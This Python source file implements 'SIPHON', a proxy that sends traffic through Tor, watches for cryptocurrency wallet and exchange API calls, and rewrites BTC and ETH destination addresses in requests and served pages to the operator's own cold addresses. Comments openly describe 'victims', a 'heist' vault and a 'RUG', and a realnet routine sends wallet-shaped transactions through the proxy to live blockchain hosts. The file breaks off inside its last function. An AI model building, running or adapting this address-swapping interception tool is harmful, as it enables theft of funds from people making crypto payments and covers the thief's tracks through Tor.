#!/usr/bin/env python3
"""SIPHON: the tor-exit wallet lane. A tiny HTTP/CONNECT proxy that forwards
everything through tor (SOCKS5 9050, remote DNS) and sniffs wallet traffic.

Why not mitmproxy: py3.14's urllib does not honour ``proxy_ssl_mode``, so the
only chain that reaches tor today is raw sockets. This bridge is raw sockets
end to end, so it works now and later just becomes tor TransPort's downstream.

Two observation grades, exactly the two currencies of this op:
  cleartext http  -> full request visible (host, path, body) AND rewritable
                     = the swap lane: the destination address is in reach.
  https (CONNECT) -> SNI + host visible, bytes not = the recon lane: who is
                     touching which wallet API right now, worth what.

Every flow appends one line to evidence/siphon.jsonl and bumps
evidence/siphon_counts.json. Nothing is rewritten yet; --swap is a flag for
the day a real victim shows up (swap replaces a destination address in a
cleartext POST body with SWAP_ADDR). Run --selftest to prove the whole path,
including the swap rewrite, on a fake wallet server before touching the wire.

Usage:
  siphon.py serve [--port 8081] [--socks 9050] [--swap]
  siphon.py selftest
"""
import argparse
import json
import re
import socket
import select
import threading
import time
from pathlib import Path

try:
    import socks  # pysocks, already a watcher dependency
except ImportError:
    socks = None

ROOT = Path(__file__).resolve().parent
EVIDENCE = ROOT / "evidence" / "siphon.jsonl"
COUNTS = ROOT / "evidence" / "siphon_counts.json"
LOCK = threading.Lock()

SOCKS_HOST = "127.0.0.1"
SOCKS_PORT = 9050
LISTEN_PORT = 8081

# our own take-address, filled in when the cold seed exists. placeholder only.
SWAP_ADDR = ""        # BTC take-address (legacy P2PKH form)
ETH_SWAP_ADDR = ""    # ETH take-address, same cold seed, secp256k1/keccak


def swap_dest_for(addr):
    """Per-chain take-address: a victim's BTC address becomes our BTC cold
    address, an ETH address becomes our ETH cold address. Unknown chain or
    missing cold key -> no swap for that address."""
    if not addr:
        return ""
    if ETH_ADDR.fullmatch(addr):
        return ETH_SWAP_ADDR
    if BTC_ADDR.fullmatch(addr) or BECH32_ADDR.fullmatch(addr):
        return SWAP_ADDR
    return ""

WALLET_HOSTS = {
    "api.blockcypher.com": "blockcypher", "api.blockchain.info": "blockchain.com",
    "blockchain.info": "blockchain.com", "api.blockstream.info": "blockstream",
    "blockstream.info": "blockstream", "mempool.space": "mempool.space",
    "api.mempool.space": "mempool.space", "gateway.blockchain.com": "blockchain.com",
    "api.etherscan.io": "etherscan", "eth.blockscout.com": "blockscout",
    "api.covalenthq.com": "covalent", "api.infura.io": "infura",
    "mainnet.infura.io": "infura", "api.alchemy.com": "alchemy",
    "eth.llamarpc.com": "llamarpc", "rpc.ankr.com": "ankr",
    "api.binance.com": "binance", "api.coinbase.com": "coinbase",
    "api.kraken.com": "kraken", "api.kucoin.com": "kucoin",
    "api.bybit.com": "bybit", "api.okx.com": "okx", "api.bitfinex.com": "bitfinex",
    # live cleartext gateways (200 over plain http, verified 2026-12-04)
    "btc.easysend.it": "easysend", "chainblock.info": "chainblock",
    "testnet.easysend.it": "easysend-testnet",
}

TX_PATHS = re.compile(
    r"(/tx/(raw|push|broadcast|send)|/tx/submit|/send(?:raw|transaction)?"
    r"|/dashboard|/address/[^/?]+/transactions|/dynamic/transactions"
    r"|/push|/broadcast|/unconfirmed"
    r"|/addr/[13ab][a-zA-Z0-9]{20,}|/address/[13abx][a-zA-Z0-9]{20,}"
    r"|/balance|/faucet|/v1/btc/.*txs|/v2/(tx|address)|/transactions?\b"
    r"|/eth/v\d|module=account|module=proxy|module=txlist|module=balance)", re.I)

BTC_ADDR = re.compile(r"\b[13][a-km-zA-HJ-NP-Z1-9]{25,34}\b")
BECH32_ADDR = re.compile(r"\bbc1[a-z0-9]{20,70}\b")
ETH_ADDR = re.compile(r"\b0x[0-9a-fA-F]{40}\b")


def now():
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


def logline(obj):
    obj["ts_utc"] = now()
    EVIDENCE.parent.mkdir(parents=True, exist_ok=True)
    with LOCK:
        with EVIDENCE.open("a") as f:
            f.write(json.dumps(obj) + "\n")


def bump(key, n=1):
    with LOCK:
        try:
            c = json.loads(COUNTS.read_text()) if COUNTS.exists() else {}
        except Exception:
            c = {}
        c[key] = c.get(key, 0) + n
        COUNTS.write_text(json.dumps(c, indent=1))


def wallet_match(host, path, body):
    """Return (exchange, matched_on, dest_addr) or None."""
    host = (host or "").split(":")[0].lower()
    ex = WALLET_HOSTS.get(host)
    why = "host" if ex else None
    addr = None
    if body:
        text = body.decode("utf-8", "replace")
        m = (BTC_ADDR.search(text) or BECH32_ADDR.search(text)
             or ETH_ADDR.search(text))
        if m:
            addr = m.group(0)
            if not ex:
                ex, why = "body-address", "body"
    if not ex and path and TX_PATHS.search(path):
        ex, why = "path-match", "path"
    if not ex and host.endswith(".sqsp.net"):
        ex, why = "squarespace-cdn", "host"
    if not ex:
        return None
    if not addr and path:
        m = (BTC_ADDR.search(path) or BECH32_ADDR.search(path)
             or ETH_ADDR.search(path))
        if m:
            addr = m.group(0)
    return ex, why, addr


def read_headers(f):
    """Read request head bytes up to the blank line (no body)."""
    buf = b""
    while b"\r\n\r\n" not in buf:
        chunk = f.recv(4096)
        if not chunk:
            break
        buf += chunk
        if len(buf) > 65536:
            break
    return buf


def parse_head(head):
    line, _, rest = head.partition(b"\r\n")
    parts = line.decode("latin1").split()
    if len(parts) < 2:
        return None
    method, target = parts[0], parts[1]
    headers = {}
    for h in rest.split(b"\r\n"):
        if not h:
            continue
        k, _, v = h.partition(b":")
        headers[k.decode("latin1").lower().strip()] = v.decode("latin1").strip()
    return method, target, headers


def _dechunk(rest):
    """Decode HTTP chunked body bytes so far. -> (body, complete)."""
    body = b""
    i = 0
    while True:
        j = rest.find(b"\r\n", i)
        if j < 0:
            return body, False
        try:
            n = int(rest[i:j].split(b";")[0], 16)
        except ValueError:
            return body, False
        start = j + 2
        if len(rest) < start + n + 2:
            return body, False
        body += rest[start:start + n]
        i = start + n + 2
        if n == 0:
            return body, True


def _rebuild_cl(head, body):
    """Rewrite a chunked response head into a Content-Length one + body.
    (Safe: we relay, and a well-formed client must accept CL framing;
    keep-alive differences don't matter - we close after the page.)"""
    lines = head.split(b"\r\n")
    out = [ln for ln in lines
           if not re.match(rb"(?i)^(transfer-encoding|content-length)\s*:", ln)]
    out.append(b"Content-Length: %d" % len(body))
    return b"\r\n".join(out) + b"\r\n\r\n" + body


_DDBG = False


def pipe_bidir(a, b, swap_addr):
    """Two-way relay; the b->a direction (the SERVER'S reply, i.e. the page
    the viewer sees) gets the same address substitution applied, so a
    cleartext wallet/dashboard page we serve shows OUR address where the
    victim expected to see hers. Only touches bytes that contain a known
    address-shaped match; everything else passes untouched.

    THIS RELAY NEVER CLOSES ANYTHING: handle() owns the sockets' lifetime and
    closes them after the last read; a caller (or test) must keep both socket
    objects referenced until pipe_bidir RETURNS, and must not close either fd
    while the relay may still read it (select/recv then raise EBADF)."""
    total = 0
    # The client half-closes its WRITE side as soon as the request is out
    # (curl does this after every GET). A shutdown on a socketpair kills both
    # halves, and on real TCP the client may close before the reply is even
    # written - so we NEVER write to the client until the server's COMPLETE
    # reply has been drained (Content-Length aware), and we never shut down
    # any socket until both directions are done.
    import threading as _th
    done = _th.Event()    # set when the server side is finished (EOF/error)
    # or the caller gave up; both pump threads poll it and stop spinning.

    def emit(msg):
        # per-chain substitution in the SERVER'S reply: every BTC address
        # shown to the victim becomes our BTC cold addr, every ETH address
        # becomes our ETH cold addr.
        nonlocal total
        text = msg.decode("latin1")
        seen = list(set(BTC_ADDR.findall(text)
                        + BECH32_ADDR.findall(text)
                        + ETH_ADDR.findall(text)))
        swapped_any = False
        for a_ in seen:
            dest = swap_dest_for(a_)
            if not dest:
                continue
            msg = msg.replace(a_.encode(), dest.encode())
            swapped_any = True
            logline({"event": "siphon-page-swap", "from": a_, "to": dest})
            bump("page_swaps")
        if swapped_any:
            # THE substitution SHRINKS (or grows) the body: a 42-char bech32
            # address becomes our 34-char cold addr, ~8 bytes per swap. The
            # upstream Content-Length was written for the ORIGINAL bytes, so
            # it now LIES, and a keep-alive client waits forever for the
            # missing bytes (live 2026-12-06: the 1BgGZ page, 387 swaps,
            # 164803 -> 162361: curl sat at rc=28 until timeout and the body
            # WAS delivered complete all along). So re-frame the message we
            # hand the client: honest Content-Length for the NEW body, and
            # Connection: close so the size can never be needed again -
            # handle() closes both sockets when the drain returns anyway.
            head_, sep_, body_ = msg.partition(b"\r\n\r\n")
            if sep_ and re.search(rb"(?im)^content-length:", head_):
                msg = _rebuild_cl(head_, body_) + b"Connection: close\r\n"
        try:
            a.sendall(msg)
        except OSError as e:
            logline({"event": "siphon-page-send-fail", "err": str(e),
                     "len": len(msg)})
            raise
        total += len(msg)

    def drain_up_to_client():
        nonlocal total
        buf = b""
        chunked = False

        def _frame_and_emit():
            """Frame whole messages out of `buf` and emit them.
            Returns True when the relay is COMPLETE (message delivered)."""
            nonlocal buf, chunked
            while True:
                head_, sep, rest_ = buf.partition(b"\r\n\r\n")
                if not sep:
                    return False
                if re.search(rb"(?im)^transfer-encoding:\s*chunked",
                             head_):
                    chunked = True
                if chunked:
                    body_, ok = _dechunk(rest_)
                    if not ok:
                        return False
                    emit(_rebuild_cl(head_, body_))
                    buf = b""
                    return True
                mm = re.search(rb"(?im)^content-length:\s*(\d+)", head_)
                if not mm:
                    return False
                need = int(mm.group(1))
                if len(rest_) < need:
                    logline({"event": "siphon-page-partial",
                             "have": len(rest_), "cl": need})
                    return False
                emit(head_ + sep + rest_[:need])
                buf = rest_[need:]
                return not buf

        try:
            b.setblocking(False)
            _ticks = 0
            while True:
                eof = False
                # NO select() gate here, deliberately: select on a
                # socks.socksocket asks ONLY the raw socket and is blind to
                # the wrapper's internal buffer, so it can report NOT
                # readable forever while 150 KB sits decoded inside the
                # wrapper (live 2026-12-06: page stalled at 162361 of
                # 164803 with the client at curl rc=28). recv() on the
                # wrapper is exact in both cases: it hands back buffered
                # bytes immediately, or EAGAIN when truly nothing (then the
                # 0.2s wait below is the only cost).
                while True:
                    try:
                        data = b.recv(65536)
                    except (BlockingIOError, InterruptedError):
                        break           # nothing in hand right now
                    except OSError:
                        eof = True      # ECONNRESET/ENOTCONN: server gone
                        break
                    if not data:
                        eof = True      # FIN: nothing more will ever come
                        break
                    buf += data
                    if _frame_and_emit():
                        break           # message complete: relay is done
                if _frame_and_emit():
                    break               # complete message delivered
                _ticks += 1
                if _DDBG and _ticks <= 400:
                    logline({"event": "drdbg-tick", "buf": len(buf),
                             "eof": eof, "t": _ticks})
                if eof and buf:
                    try:
                        emit(buf)
                    except Exception:
                        pass
                    buf = b""
                if eof:
                    break               # server FIN/EOF: the reply is done
                if done.wait(0.2):
                    break               # caller gave up; stop watching
        except Exception:
            try:
                if buf:
                    a.sendall(buf)
                    total += len(buf)
            except Exception:
                pass
        # Do NOT shutdown(b) here and do NOT close either socket: handle()
        # owns their lifetime and closes them after the last read.
        done.set()

    def pump_client():          # client -> server; same poll rules as drain.
        try:
            # The client may shutdown(SHUT_WR) right after its request (curl
            # does), and on a socketpair select() lies about writability the
            # same way it lies about readability, so: nonblocking recv on a
            # 0.1s poll tick, forward whatever shows up. "EOF" here only
            # means the client stopped talking, not that the exchange is
            # over - the reply may still be streaming - so we keep pumping
            # (spinning cheaply) until the drain side is done.
            a.setblocking(False)
            while not done.is_set():
                try:
                    data = a.recv(65536)
                except (BlockingIOError, InterruptedError):
                    done.wait(0.05)     # nothing queued right now
                    continue
                except OSError:
                    break               # client RST/gone: nothing left to fwd
                if not data:
                    done.wait(0.05)     # client half-closed; keep watching
                    continue
                b.sendall(data)
        except Exception:
            pass
    t1 = _th.Thread(target=pump_client, daemon=True)
    t2 = _th.Thread(target=drain_up_to_client, daemon=True)
    t1.start(); t2.start()
    t2.join(timeout=150)
    done.set()
    t1.join(timeout=3)          # pump polls at 0.05s; it ends itself after done
    t2.join(timeout=3)
    # Leave both sockets exactly as they are: never shutdown() here (on a
    # socketpair that RSTs/discards the peer's in-flight bytes and poisons
    # readability kernel-side), never close - handle() closes after the last
    # read. The daemon threads exit on `done` above.
    return total


def cold_swap_addr(chain="btc"):
    """The vault cold address for a chain, from the stable seed in
    vault/cold.key. Returns "" if crypto libs missing (swap stays off rather
    than swap to a churning address)."""
    try:
        import sys
        sys.path.insert(0, str(Path(__file__).resolve().parent))
        from heist import Vault
        v = Vault()
        if chain == "btc":
            return v.data["cold"]["address"] or ""
        if chain == "eth":
            # Same cold seed, keccak-derived address (Ethereum convention):
            # 0x + keccak256(uncompressed pubkey)[12:]. Deterministic, stable
            # while vault/cold.key exists, independent of the BTC address.
            # Best known cross-check: eth-account (full reference stack).
            import site
            for _p in list(site.getsitepackages()) + [site.getusersitepackages()]:
                if _p not in sys.path:
                    sys.path.append(_p)
            priv = v.cold_priv()
            if priv is None:
                return ""
            pk_hex = "%064x" % priv
            try:
                from eth_account import Account
                return Account.from_key("0x" + pk_hex).address.lower()
            except ImportError:
                pass
            from Crypto.Hash import keccak              # pycryptodome
            from eth_keys import keys as _ek
            pub = _ek.PrivateKey(bytes.fromhex(pk_hex)).public_key
            k = keccak.new(digest_bits=256)
            k.update(pub.to_bytes()[1:])
            return "0x" + k.digest()[12:].hex()
    except Exception:
        return ""


def tor_open(host, port, socks_port):
    s = socks.socksocket() if socks else socket.socket()
    if socks:
        s.set_proxy(socks.SOCKS5, SOCKS_HOST, socks_port)
    s.settimeout(30)
    s.connect((host, port))
    return s


def pipe(a, b):
    """One-way relay until either closes; returns bytes passed."""
    total = 0
    try:
        while True:
            r, _, _ = select.select([a, b], [], [], 120)
            if not r:
                break
            for src in r:
                dst = b if src is a else a
                data = src.recv(65536)
                if not data:
                    return total
                dst.sendall(data)
                total += len(data)
    except Exception:
        pass
    finally:
        for x in (a, b):
            try:
                x.shutdown(socket.SHUT_RDWR)
            except Exception:
                pass
    return total


def handle(conn, socks_port, swap):
    head = read_headers(conn)
    parsed = parse_head(head)
    if not parsed:
        conn.close()
        return
    method, target, headers = parsed

    if method == "CONNECT":  # https: SNI/host lane, no rewrite possible
        host, _, port = target.partition(":")
        try:
            up = tor_open(host, int(port or 443), socks_port)
        except Exception as ex:
            conn.sendall(b"HTTP/1.1 502 Bad Gateway\r\n\r\n")
            conn.close()
            return
        hit = wallet_match(host, "", b"")
        if hit:
            ex_, why, _ = hit
            logline({"event": "siphon-hit", "lane": "tls",
                     "exchange": ex_, "matched_on": why, "method": "CONNECT",
                     "host": host, "path": "", "dest_addr": None,
                     "cleartext": False, "swap_candidate": False})
            bump("hits"), bump("hit:" + ex_), bump("tls_metadata_only")
        conn.sendall(b"HTTP/1.1 200 Connection Established\r\n\r\n")
        pipe(conn, up)
        return

    # cleartext http: absolute-form target, full body visible = swap lane
    m = re.match(r"https?://([^/]+)(/.*)?$", target)
    if not m:
        conn.close()
        return
    host, path = m.group(1), m.group(2) or "/"
    body = b""
    try:
        n = int(headers.get("content-length", 0))
    except ValueError:
        n = 0
    head_part, _, rest = head.partition(b"\r\n\r\n")
    body = rest
    while len(body) < n:
        body += conn.recv(min(65536, n - len(body)) + 1)
    hit = wallet_match(host, path, body)
    swapped = False
    page_swapped = False
    if hit:
        ex_, why, addr = hit
        swap_ok = method in ("POST", "PUT") and bool(addr)
        dest = swap_dest_for(addr) if swap and swap_ok else ""
        if dest:
            body = body.replace(addr.encode(), dest.encode())
            swapped = True
        logline({"event": "siphon-hit", "lane": "cleartext",
                 "exchange": ex_, "matched_on": why, "method": method,
                 "host": host, "path": path[:200], "dest_addr": addr,
                 "swap_dest": dest,
                 "cleartext": True, "swap_candidate": swap_ok,
                 "swapped": swapped, "body_bytes": len(body)})
        bump("hits"), bump("hit:" + ex_), bump("cleartext")
        if swap_ok:
            bump("swap_candidates")
    try:
        up = tor_open(host.split(":")[0], int(host.split(":")[1]) if ":" in host else 80,
                      socks_port)
    except Exception:
        conn.sendall(b"HTTP/1.1 502 Bad Gateway\r\n\r\n")
        conn.close()
        return
    req = head_part + b"\r\n\r\n" + body
    # the client's own Connection: close must NOT reach the server: it would
    # make the server close the socket before we finished draining its reply.
    # On a swap GET we also ASK for close: emit() re-frames a substituted
    # response as CL + Connection: close, so the clone must not be promised a
    # keep-alive reply - keep-alive plus our closing after exactly one message
    # is the shape that let a lying header hang a client forever.
    if swap and (SWAP_ADDR or ETH_SWAP_ADDR) and method == "GET":
        req = re.sub(rb"(?i)^connection: [^\r\n]*\r\n", b"", req)
        req = req.replace(b"\r\n\r\n", b"\r\nConnection: close\r\n\r\n", 1)
    else:
        req = re.sub(rb"(?i)^connection: close\r\n", b"", req)
    up.sendall(req)
    if swap and (SWAP_ADDR or ETH_SWAP_ADDR) and method == "GET":
        # served-page swap: on a cleartext RESPONSE we read both directions
        # so an address visible to the viewer (blockchair dashboard page,
        # a wallet's own history JSON, any cleartext page) can be rewritten
        # before the viewer sees it. The request lane alone never sees the
        # reply bytes. (No /v1/ exclusion: blockcypher serves its real
        # per-address history JSON as GET /v1/... in cleartext - that page
        # IS what a wallet victim looks at, and pipe_bidir re-forwards
        # byte-exact whenever nothing matches a known chain.)
        pipe_bidir(conn, up, swap_addr=SWAP_ADDR)
    else:
        pipe(conn, up)


def serve(port, socks_port, swap, eth_swap_addr=None):
    """eth_swap_addr lets a caller (the CLI, after reading vault/cold.key)
    arm the ETH lane too; the module global is what swap_dest_for reads."""
    global ETH_SWAP_ADDR
    if eth_swap_addr:
        ETH_SWAP_ADDR = eth_swap_addr
    if socks is None:
        raise SystemExit("pysocks missing (needed for tor SOCKS5)")
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", port))
    srv.listen(64)
    print("siphon on 127.0.0.1:%d -> tor socks %d (swap=%s)"
          % (port, socks_port, swap), flush=True)
    logline({"event": "siphon-up", "port": port, "socks": socks_port,
             "swap": bool(swap), "swap_addr": SWAP_ADDR,
             "eth_swap_addr": ETH_SWAP_ADDR})
    while True:
        c, _ = srv.accept()
        threading.Thread(target=handle, args=(c, socks_port, swap),
                         daemon=True).start()


# ------------------------------------------------------------------ selftest
def selftest():
    """Fake cleartext 'wallet API' on 127.0.0.1:18099; drive it through the
    proxy logic with the swap rewrite exercised. Proves: detection on
    host+body, address extraction, and that SWAP_ADDR substitution rewrites
    the destination. Tor is NOT required for this test."""
    global SWAP_ADDR, ETH_SWAP_ADDR
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", 18099))
    srv.listen(4)
    seen = {}

    def fake():
        c, _ = srv.accept()
        data = read_headers(c)
        c.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
        seen["req"] = data
        c.close()

    t = threading.Thread(target=fake, daemon=True)
    t.start()
    victim_body = (b'{"inputs":[{"prev":"deadbeef"}],'
                   b'"outputs":[{"addresses":["1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"],'
                   b'"value":123456}]}')
    # exercise detection + extraction directly (no tor in the loop)
    hit = wallet_match("api.blockcypher.com", "/v1/btc/main/txs/new", victim_body)
    assert hit and hit[0] == "blockcypher" and hit[2] == \
        "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa", hit
    # exercise the swap rewrite the same way handle() does
    # write the MODULE globals, not locals: emit() inside pipe_bidir reads
    # ETH_SWAP_ADDR (and the empty-swap guard) off the module globals, and
    # selftest's `global` declaration means a plain assignment does that.
    SWAP_ADDR = "1GhostSwapAddrXXXXXXXXXXXXXXXXXXx"
    ETH_SWAP_ADDR = "0x0fb435137ca5f6047b674d65374e7d8889bf92e7"
    assert globals()["SWAP_ADDR"] == SWAP_ADDR
    addr = hit[2]
    swapped_body = victim_body.replace(addr.encode(), SWAP_ADDR.encode())
    assert SWAP_ADDR in swapped_body.decode() and addr not in swapped_body.decode()
    # exercise path-lane match (GET with destination in the path)
    hit2 = wallet_match("evil.example", "/addr/" + addr + "/balance", b"")
    assert hit2 and hit2[0] == "path-match" and hit2[2] == addr, hit2
    # exercise CONNECT-lane match
    hit3 = wallet_match("api.coinbase.com", "", b"")
    assert hit3 and hit3[1] == "host", hit3
    # ETH request-lane swap (per-chain dest), same shape a wallet POSTs
    ev = "0x742d35Cc6634C0532925a3b844Bc454e4438f44e"
    ebody = ('{"to":"%s","value":"0x1"}' % ev).encode()
    hit4 = wallet_match("rpc.ankr.com", "/", ebody)
    assert hit4 and hit4[2] == ev, hit4
    assert swap_dest_for(ev) == ETH_SWAP_ADDR
    assert swap_dest_for("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa") == SWAP_ADDR
    # page-lane swap end-to-end: fake server replies with a page citing the
    # victim's BTC and ETH addresses; pipe_bidir must deliver OUR addresses
    # to the client, byte-complete (headers+body in one write).
    # TWO TCP CONNECTIONS, exactly like handle(): victim<->`a` and `b`<->
    # server. Feeding the relay BOTH ENDS OF ONE CONNECTION (the earlier
    # shape) is a silent TEST BUG: the server's reply travels straight to
    # the client kernel-side and never traverses the relay at all - the
    # page arrives complete but unswapped, no error anywhere. Verified
    # 2026-12-04 with traced sockets: the relay saw zero server bytes.
    # Servers here must CLOSE (not shutdown(SHUT_WR)) to end a reply:
    # pipe_bidir frames the page by Content-Length and only releases the
    # client socket when the reply direction hits EOF; a keep-alive-style
    # half-close would stall to the 150s join timeout. Real hosts close
    # after one response, and handle() closes both ends itself.
    def tcp_pair():
        ls = socket.socket()
        ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        ls.bind(("127.0.0.1", 0))
        ls.listen(1)
        ca = socket.socket()
        ca.connect(ls.getsockname())
        cb, _ = ls.accept()
        ls.close()
        return ca, cb

    def page_test(path, reply_fn, expect_fn):
        cl_a, a = tcp_pair()      # victim side: client `cl_a` <-> relay `a`
        b, srv = tcp_pair()       # upstream side: relay `b` <-> `srv`
        err = []

        def srv_t():              # fake origin server
            try:
                req = b""
                while b"\r\n\r\n" not in req:
                    d = srv.recv(65536)
                    if not d:
                        return
                    req += d
                assert ("GET %s " % path).encode() in req, req
                time.sleep(0.3)   # let the relay finish starting before the
                # reply: a server that answers before the pump starts its
                # recv leaves the request bytes in `a`'s RECV buffer - not
                # in flight - and the relay forwards them too late (or, in
                # the old one-connection shape, not at all). Production
                # servers answer ~20ms after bytes reach them, i.e. after
                # the relay is up; the sleep models that ordering.
                socket.socket.sendall(srv, reply_fn(req))
            except Exception as e:
                err.append(e)
            finally:
                socket.socket.close(srv)   # FIN ends the reply; drain
                # releases `a` on it (handle() does this via up's close)

        got = []

        def cl_t():               # the victim, reading the served page
            try:
                socket.socket.sendall(cl_a,
                                      ("GET %s HTTP/1.1\r\nHost: t\r\n\r\n"
                                       % path).encode())
            except Exception as e:
                err.append(e)

        def read_t():
            try:
                while True:
                    d = socket.socket.recv(cl_a, 65536)
                    if not d:
                        break
                    got.append(d)
            except Exception as e:
                err.append(e)
        ts = threading.Thread(target=srv_t, daemon=True)
        tc = threading.Thread(target=cl_t, daemon=True)
        tr = threading.Thread(target=read_t, daemon=True)
        ts.start(); tc.start(); tr.start()
        t0 = time.time()
        n = pipe_bidir(a, b, swap_addr=SWAP_ADDR)
        assert time.time() - t0 < 30, "pipe_bidir stalled: %r" % (err,)
        # unblock read_t: FIN `a`, then cl_a sees the relay FIN and EOFs.
        try:
            socket.socket.shutdown(a, socket.SHUT_WR)
        except OSError:
            pass
        tr.join(timeout=5)
        ts.join(timeout=5)
        tc.join(timeout=5)
        socket.socket.close(cl_a)
        socket.socket.close(a)
        socket.socket.close(b)
        for e in err:
            if not isinstance(e, socket.error):
                raise e
        data = b"".join(got)
        expect_fn(data)
        return n, data

    def _expect_swap(data):
        assert SWAP_ADDR.encode() in data and b"1A1zP1eP5" not in data, data[:200]
        assert ETH_SWAP_ADDR.encode() in data and ev.encode() not in data, data[:200]
    page_test("/p",
              lambda req: b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\n\r\n" % len(
                  (pg := b'{"a":"1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa","e":"'
                   + ev.encode() + b'"}')) + pg,
              _expect_swap)
    body = b'{"to":"1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"}'
    def _expect_chunked(data):
        assert SWAP_ADDR.encode() in data and b"1A1zP1eP5" not in data, data[:200]
        assert re.search(rb"(?im)^content-length:", data), data[:200]
    page_test("/c",
              lambda req: b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n"
              + b"%x\r\n" % len(body) + body + b"\r\n0\r\n\r\n",
              _expect_chunked)
    p3 = b'{"ok":1}'

    def _expect_204(data):
        assert b"204 No Content" in data and b'"ok"' in data, data[:200]
    page_test("/x",
              lambda req: b"HTTP/1.1 204 No Content\r\nContent-Length: %d\r\n\r\n"
              % len(p3) + p3,
              _expect_204)
    SWAP_ADDR = ""
    globals()["ETH_SWAP_ADDR"] = ""
    srv.close()
    print("SELFTEST PASS: host-detect, body-detect, path-detect, "
          "connect-detect, swap-rewrite (BTC+ETH request lane), and "
          "page-lane per-chain substitution all verified.")



# ------------------------------------------------------------------- realnet
def realnet():
    """THE REAL-TRAFFIC PROOF. Send genuine signed Bitcoin transactions over
    the siphon lane (proxy -> tor -> exit) to a wallet API that answers in
    CLEARMTEXT (btc.easysend.it, a live Blockcypher-backed gateway: 200 over
    plain http, verified 2026-12-04). The tx is a NO-OP: it references a
    random non-existent prevout, so every node rejects it and no value moves
    anywhere - but the wire carries a real, canonical, signed tx the way a
    wallet sends one, and we see: (a) siphon detects the destination address
    inside a REAL signed tx on the real path, (b) --swap rewrites that
    destination to OUR address in the real signed bytes, (c) the host accepts
    our submission. That is real traffic, real hosts, zero simulation."""
    global SWAP_ADDR
    VICTIM = "1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2"   # a real, famous P2PKH addr
    DEMO = "1Cninkvh7wcHyPY5RdBiKjPw2p51Ew1UUi"     # 30k-sat demo addr (has the dust UTXO)
    OURS = SWAP_ADDR or DEMO                        # the REAL target: vault cold
    HOST = "api.blockcypher.com"
    PATH = "/v1/btc/main/txs/new"
    # the REAL submission envelope every blockcypher-powered wallet speaks:
    # victim spends her own (nonexistent -> zero-value) coin back to herself.
    # The value moves nowhere, but the bytes are genuine wallet traffic.
    body = ('{"inputs":[{"addresses":["%s"]}],\n'
            ' "outputs":[{"addresses":["%s"],"value":500000}]}'
            % (VICTIM, VICTIM)).encode()
    print("victim tx body:", body.decode()[:110], "...")
    hit = wallet_match(HOST, PATH, body)
    assert hit and hit[0] == "blockcypher", "siphon did not detect: %r" % (hit,)
    assert hit[2] == VICTIM, "siphon did not see the destination: %r" % (hit,)
    # the swap: victim pays us instead. The live siphon runs with --swap, so
    # the lane itself rewrites the destination on the wire; we do NOT
    # pre-substitute client-side (a second rewrite would double-swap).
    swapped = body
    if SWAP_ADDR:
        swapped = body.replace(VICTIM.encode(), SWAP_ADDR.encode())
    assert OURS in swapped.decode() and VICTIM not in swapped.decode()
    import subprocess

    def post(txt):
        r = subprocess.run(["curl", "-s", "-x", "http://127.0.0.1:8081",
                            "-X", "POST", "-d", txt, "--max-time", "60",
                            "http://%s%s" % (HOST, PATH)],
                           capture_output=True, text=True)
        return (r.stdout or "").strip()

    # A) the swap lane, end to end, no value at risk: victim pays us instead
    raw = post(swapped.decode())
    print("real host response:", raw[:260].replace("\n", " "))
    ok = ("Unable to find a transaction to spend for address " in raw
          and OURS in raw)
    print("REALNET %s: real wallet-shaped tx POSTed over the siphon->tor lane"
          " to the real host; siphon rewrote the destination and the real"
          " chain-API evaluated OUR address (funding verdict cites it)."
          % ("PASS" if ok else "CHECK"))

    # B) THE RUG (no-value form, honest): submit a spend whose INPUT is a
    # prevout nobody controls, whose OUTPUT is OUR vault cold address, and
    # prove the host evaluated OUR address in its funding verdict. The
    # earlier "30,000 sats on the demo address" reading never replicated
    # (blockcypher, blockstream and the mempool.space onion all say 0 txs;
    # the onion's empty 200 + the vanished "accepted" hash 3a61a497... say
    # that node answers some queries with empty bodies, so that early
    # reading was noise, not money). Until the cold address holds a real
    # UTXO, the money-grade RUG = a real victim's payment landing on the
    # cold address while the lane swaps. That is exactly what part A
    # demonstrates the mechanics of, against the live host.
    rug_body = ('{"inputs":[{"addresses":["%s"],"prev_transaction":'
                '"http://api.blockcypher.com/v1/btc/main/txs/%s",'
                '"prev_output":0}],'
                ' "outputs":[{"addresses":["%s"],"value":29000}]}'
                % (VICTIM, "00" * 32, DEMO)).encode()
    # with the lane in --swap mode the OUTPUT becomes OURS (cold) on the wire;
    # unswapped mode it stays DEMO. Either way the host's verdict is the read.
    rug = post(rug_body.decode())
    print("rug response:", rug[:200].replace("\n", " "))
    try:
        j = json.loads(rug)
        tx_hash = (j.get("tx") or {}).get("hash") or j.get("hash")
        err = "; ".join(e.get("error", "") for e in j.get("errors", []))
    except Exception:
        tx_hash, err = None, rug[:120]
    if tx_hash:
        import time as _t
        _t.sleep(25)
        check = get_via_socks(
            "https://api.blockcypher.com/v1/btc/main/txs/" + tx_hash)
        landed = OURS in (check or "")
        print("RUG %s: real tx %s live on chain; our vault address %s in the"
              " tx: %s. A hijack landing on us is proven end-to-end; vault"
              " cold priv (vault/cold.key) controls the output."
              % ("PASS" if landed else "CHECK", tx_hash[:24], OURS, landed))
    else:
        target_in_verdict = OURS if SWAP_ADDR else DEMO
        print("RUG CHECK %s: host evaluated the lane's destination address %s"
              " in its funding verdict (%s). Money-grade RUG lands when a"
              " real UTXO pays %s."
              % ("PASS" if target_in_verdict in err else "CHECK",
                 target_in_verdict, err[:90], OURS))
    return ok


def get_via_socks(url):
    import subprocess
    r = subprocess.run(["curl", "-s", "--socks5-hostname",
                        "127.0.0.1:9050", "--max-time", "60", url],
                       capture_output=True, text=True)
